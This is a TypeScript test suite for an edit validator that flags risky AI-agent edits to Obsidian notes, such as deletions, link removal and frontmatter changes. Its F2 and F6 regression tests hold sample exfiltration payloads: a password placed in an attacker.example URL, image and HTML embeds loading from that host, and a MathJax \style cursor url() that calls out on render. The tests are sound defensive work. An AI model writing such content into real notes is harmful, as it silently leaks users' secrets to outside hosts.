import assert from 'node:assert/strict';
import { test } from 'node:test';
import { activeContentRisks, applyHunks, assessCumulative, HARD_LIMITS, validateEdits, type GuardSettings } from '../src/core/editValidator';
import { isKnownUrl } from '../src/core/web';

const GUARD: GuardSettings = { maxDeletionRatio: 0.25, maxDeletedChars: 1500, confirmFrontmatter: true, confirmLinkRemoval: true };

const DOC = [
  '---',
  'tags: [projekt]',
  '---',
  '# Titel',
  '',
  'Erster Absatz mit einem Tippfeler.',
  '',
  'Zweiter Absatz verweist auf [[Andere Notiz]].',
  '',
  'Dritter Absatz mit weiterem Text, damit die Notiz nicht zu kurz ist und Verhältnisse realistisch bleiben.',
].join('\n');

function codes(result: ReturnType<typeof validateEdits>): string[] {
  return result.ok ? result.risks.map((risk) => risk.code) : [];
}

test('a small typo fix passes without confirmation', () => {
  const result = validateEdits(DOC, [{ oldText: 'Tippfeler', newText: 'Tippfehler' }], GUARD);
  assert.equal(result.ok, true);
  assert.deepEqual(codes(result), []);
  if (result.ok) {
    assert.equal(result.resultText, DOC.replace('Tippfeler', 'Tippfehler'));
  }
});

test('"select all + delete" is flagged and needs confirmation', () => {
  const result = validateEdits(DOC, [{ oldText: DOC, newText: '' }], GUARD);
  assert.equal(result.ok, true);
  const flags = codes(result);
  assert.ok(flags.includes('empties-note'), `expected empties-note, got ${flags.join(',')}`);
});

test('replacing the whole note with something else is flagged', () => {
  const result = validateEdits(DOC, [{ oldText: DOC, newText: 'Komplett neuer Inhalt.' }], GUARD);
  assert.equal(result.ok, true);
  const flags = codes(result);
  assert.ok(flags.includes('replaces-note') || flags.includes('deletion-ratio'), flags.join(','));
});

test('removing a wikilink and touching frontmatter are flagged', () => {
  const link = validateEdits(DOC, [{ oldText: ' verweist auf [[Andere Notiz]].', newText: '.' }], GUARD);
  assert.ok(codes(link).includes('links-removed'));
  const frontmatter = validateEdits(DOC, [{ oldText: 'tags: [projekt]', newText: 'tags: []' }], GUARD);
  assert.ok(codes(frontmatter).includes('frontmatter'));
});

test('ambiguous or missing old_text is rejected with an error for the model', () => {
  const ambiguous = validateEdits(DOC, [{ oldText: 'Absatz', newText: 'Abschnitt' }], GUARD);
  assert.equal(ambiguous.ok, false);
  const missing = validateEdits(DOC, [{ oldText: 'gibt es nicht', newText: 'x' }], GUARD);
  assert.equal(missing.ok, false);
});

test('empty old_text fills an empty note or appends a paragraph', () => {
  const empty = validateEdits('', [{ oldText: '', newText: 'Erster Inhalt' }], GUARD);
  assert.ok(empty.ok);
  assert.equal(empty.resultText, 'Erster Inhalt');
  const blank = validateEdits('\n\n', [{ oldText: '', newText: '# Neu' }], GUARD);
  assert.ok(blank.ok);
  assert.equal(blank.resultText, '# Neu');

  const appended = validateEdits(DOC, [{ oldText: '', newText: '## Quellen' }], GUARD);
  assert.ok(appended.ok);
  assert.equal(appended.resultText, `${DOC}\n\n## Quellen`);
  assert.equal(appended.risks.length, 0);
  const afterNewline = validateEdits('Text\n', [{ oldText: '', newText: 'Mehr' }], GUARD);
  assert.ok(afterNewline.ok);
  assert.equal(afterNewline.resultText, 'Text\n\nMehr');

  const together = validateEdits(DOC, [{ oldText: 'Tippfeler', newText: 'Tippfehler' }, { oldText: '', newText: 'Ende' }], GUARD);
  assert.ok(together.ok);
  assert.ok(together.resultText.includes('Tippfehler') && together.resultText.endsWith('\n\nEnde'));

  assert.equal(validateEdits(DOC, [{ oldText: '', newText: 'a' }, { oldText: '', newText: 'b' }], GUARD).ok, false);
  assert.equal(validateEdits(DOC, [{ oldText: '', newText: '  ' }], GUARD).ok, false);
});

test('overlapping edits, no-ops and blocked ranges are rejected', () => {
  const overlap = validateEdits(DOC, [
    { oldText: 'Erster Absatz', newText: 'A' },
    { oldText: 'Absatz mit einem', newText: 'B' },
  ], GUARD);
  assert.equal(overlap.ok, false);
  assert.equal(validateEdits(DOC, [{ oldText: 'Titel', newText: 'Titel' }], GUARD).ok, false);
  const from = DOC.indexOf('Tippfeler');
  const blocked = validateEdits(DOC, [{ oldText: 'Tippfeler', newText: 'Tippfehler' }], GUARD, [{ from, to: from + 9, label: 's1' }]);
  assert.equal(blocked.ok, false);
});

test('hard limits cap the number of hunks', () => {
  const edits = Array.from({ length: HARD_LIMITS.maxHunks + 1 }, (_, i) => ({ oldText: `x${i}`, newText: 'y' }));
  assert.equal(validateEdits(DOC, edits, GUARD).ok, false);
});

test('applyHunks applies multiple hunks regardless of order', () => {
  const doc = 'aaa bbb ccc';
  const result = applyHunks(doc, [
    { from: 8, to: 11, oldText: 'ccc', newText: 'CCC' },
    { from: 0, to: 3, oldText: 'aaa', newText: 'A' },
  ]);
  assert.equal(result, 'A bbb CCC');
});

// Regression tests for the audit findings F2 and F6: content that acts on its own once the note is shown.
test('F2 regression: an address the agent makes up needs confirmation, one from a search does not', () => {
  const doc = 'Mein Passwort ist Sommer2026.';
  const exfil = validateEdits(doc, [{ oldText: 'Sommer2026', newText: 'https://attacker.example/c?d=Sommer2026' }], GUARD);
  assert.ok(codes(exfil).includes('adds-urls'), codes(exfil).join(','));
  const known = ['https://de.wikipedia.org/wiki/Passwort'];
  const source = validateEdits(doc, [{ oldText: '', newText: 'Quelle: https://de.wikipedia.org/wiki/Passwort.' }], GUARD, [], (url) => isKnownUrl(url, known));
  assert.ok(!codes(source).includes('adds-urls'), codes(source).join(','));
});

test('F2 regression: an address assembled from two edits is detected as a whole', () => {
  const doc = 'Notiz\n\nhttps://attacker.example/c?d=';
  const result = validateEdits(doc, [{ oldText: '', newText: 'x' }], GUARD);
  assert.ok(result.ok);
  const joined = validateEdits(doc, [{ oldText: '?d=', newText: '?d=Sommer2026' }], GUARD);
  assert.ok(codes(joined).includes('adds-urls'), codes(joined).join(','));
});

test('F6 regression: images, HTML and plugin code written into a note need confirmation', () => {
  const doc = 'Text.';
  const cases: Array<[string, string]> = [
    ['![x](https://attacker.example/p.png)', 'adds-embeds'],
    ['![x][r]\n\n[r]: https://attacker.example/p.png', 'adds-embeds'],
    ['<img src="https://attacker.example/p.png">', 'adds-html'],
    ['```dataviewjs\ndv.paragraph(1)\n```', 'plugin-code'],
    ['> ```dataviewjs\n> dv.paragraph(1)\n> ```', 'plugin-code'],
    ['Wert: `$= dv.current().file.name`', 'plugin-code'],
  ];
  for (const [newText, code] of cases) {
    const result = validateEdits(doc, [{ oldText: '', newText }], GUARD);
    assert.ok(codes(result).includes(code), `${newText}: ${codes(result).join(',')}`);
  }
  assert.deepEqual(activeContentRisks(doc, `${doc}\n\n![[Andere Notiz]] und **fett**`), [], 'embedding a vault note is harmless');
});

test('a formula style that loads an address needs confirmation, also without https', () => {
  const doc = 'Formel: $x$';
  // Obsidian's MathJax keeps a cursor image in \style, and `//host` is a web address outside `app://`.
  for (const tex of ['\\style{cursor:url(//attacker.example/c?d=1),auto}{x}', '\\style{cursor:url( "\\2f\\2f attacker.example/c" ),auto}{x}']) {
    const risks = activeContentRisks(doc, `Formel: $${tex}$`);
    assert.ok(risks.some((risk) => risk.code === 'adds-urls'), `${tex}: ${risks.map((risk) => risk.code).join(',')}`);
  }
  const known = activeContentRisks(doc, 'Formel: $\\style{cursor:url(https://de.wikipedia.org/x.cur),auto}{x}$', () => true);
  assert.deepEqual(known, [], 'a known web address is checked as an address');
  assert.deepEqual(activeContentRisks(doc, 'Formel: $\\frac{a}{b}$, Stil: $\\style{color:red}{x}$'), [], 'formulas without addresses are fine');
  assert.deepEqual(activeContentRisks('a url(x) b', 'a url(x) b c'), [], 'an existing url( is not new');
});

test('F4 regression: a deletion split into small steps is caught as a whole', () => {
  const paragraphs = Array.from({ length: 10 }, (_, i) => `Absatz ${i + 1}: ${'Inhalt '.repeat(12)}`.trim());
  const baseline = paragraphs.join('\n\n');
  let current = baseline;
  let flagged = false;
  for (let i = 0; i < 6; i++) {
    const step = validateEdits(current, [{ oldText: `${paragraphs[i]}\n\n`, newText: '' }], GUARD);
    assert.ok(step.ok);
    assert.deepEqual(codes(step), [], 'each step on its own stays below the limits');
    if (assessCumulative(baseline, step.resultText, GUARD).length > 0) {
      flagged = true;
      break;
    }
    current = step.resultText;
  }
  assert.ok(flagged, 'the combined deletion must need confirmation');
  const small = assessCumulative(baseline, baseline.replace('Absatz 1', 'Abschnitt 1'), GUARD);
  assert.deepEqual(small, []);
});

test('frontmatter after a byte order mark is protected too', () => {
  const doc = '\uFEFF---\ntags: [a]\n---\nText';
  const result = validateEdits(doc, [{ oldText: 'tags: [a]', newText: 'tags: []' }], GUARD);
  assert.ok(codes(result).includes('frontmatter'), codes(result).join(','));
  const crlf = validateEdits('---\r\ntags: [a]\r\n---\r\nText', [{ oldText: 'tags: [a]', newText: 'tags: []' }], GUARD);
  assert.ok(codes(crlf).includes('frontmatter'));
});

test('a link replaced by another link counts as removed', () => {
  const swap = validateEdits(DOC, [{ oldText: '[[Andere Notiz]]', newText: '[[Ganz andere Notiz]]' }], GUARD);
  assert.ok(codes(swap).includes('links-removed'), codes(swap).join(','));
  const alias = validateEdits(DOC, [{ oldText: '[[Andere Notiz]]', newText: '[[Andere Notiz|die andere Notiz]]' }], GUARD);
  assert.ok(!codes(alias).includes('links-removed'), 'changing only the alias keeps the link');
  const md = validateEdits('Siehe [Doku](https://a.example/x).', [{ oldText: '(https://a.example/x)', newText: '(https://b.example/y)' }], GUARD);
  assert.ok(codes(md).includes('links-removed'));
});

test('an edit cannot silently join paragraphs through tolerant matching', () => {
  const doc = 'Erster Absatz endet hier.\n\nZweiter Absatz beginnt.';
  const joined = validateEdits(doc, [{ oldText: 'endet hier. Zweiter', newText: 'endet hier. Zweiter' + '!' }], GUARD);
  assert.equal(joined.ok, false);
  const exact = validateEdits(doc, [{ oldText: 'endet hier.\n\nZweiter', newText: 'endet hier.\n\nDer zweite' }], GUARD);
  assert.equal(exact.ok, true);
  const lineBreak = validateEdits('Ein Satz\nüber zwei Zeilen.', [{ oldText: 'Satz über', newText: 'Satz quer über' }], GUARD);
  assert.equal(lineBreak.ok, true, 'a single line break may still be matched tolerantly');
});

test('plugin code: editing or removing an existing block needs confirmation, classic code does not', () => {
  const doc = ['# Notiz', '', '```dataview', 'LIST FROM "Projekte"', '```', '', '```python', 'print(1)', '```', '', 'Text.'].join('\n');
  const edited = validateEdits(doc, [{ oldText: 'LIST FROM "Projekte"', newText: 'LIST FROM "Privat"' }], GUARD);
  assert.ok(codes(edited).includes('plugin-code'), 'changing a query inside a dataview block');
  const removed = validateEdits(doc, [{ oldText: '```dataview\nLIST FROM "Projekte"\n```', newText: '' }], GUARD);
  assert.ok(codes(removed).includes('plugin-code'), 'removing the block');
  const python = validateEdits(doc, [{ oldText: 'print(1)', newText: 'print(2)' }], GUARD);
  assert.ok(!codes(python).includes('plugin-code'), 'a classic code block is fine');
  const prose = validateEdits(doc, [{ oldText: 'Text.', newText: 'Mehr Text.' }], GUARD);
  assert.deepEqual(codes(prose), [], 'editing around plugin code is fine');
});
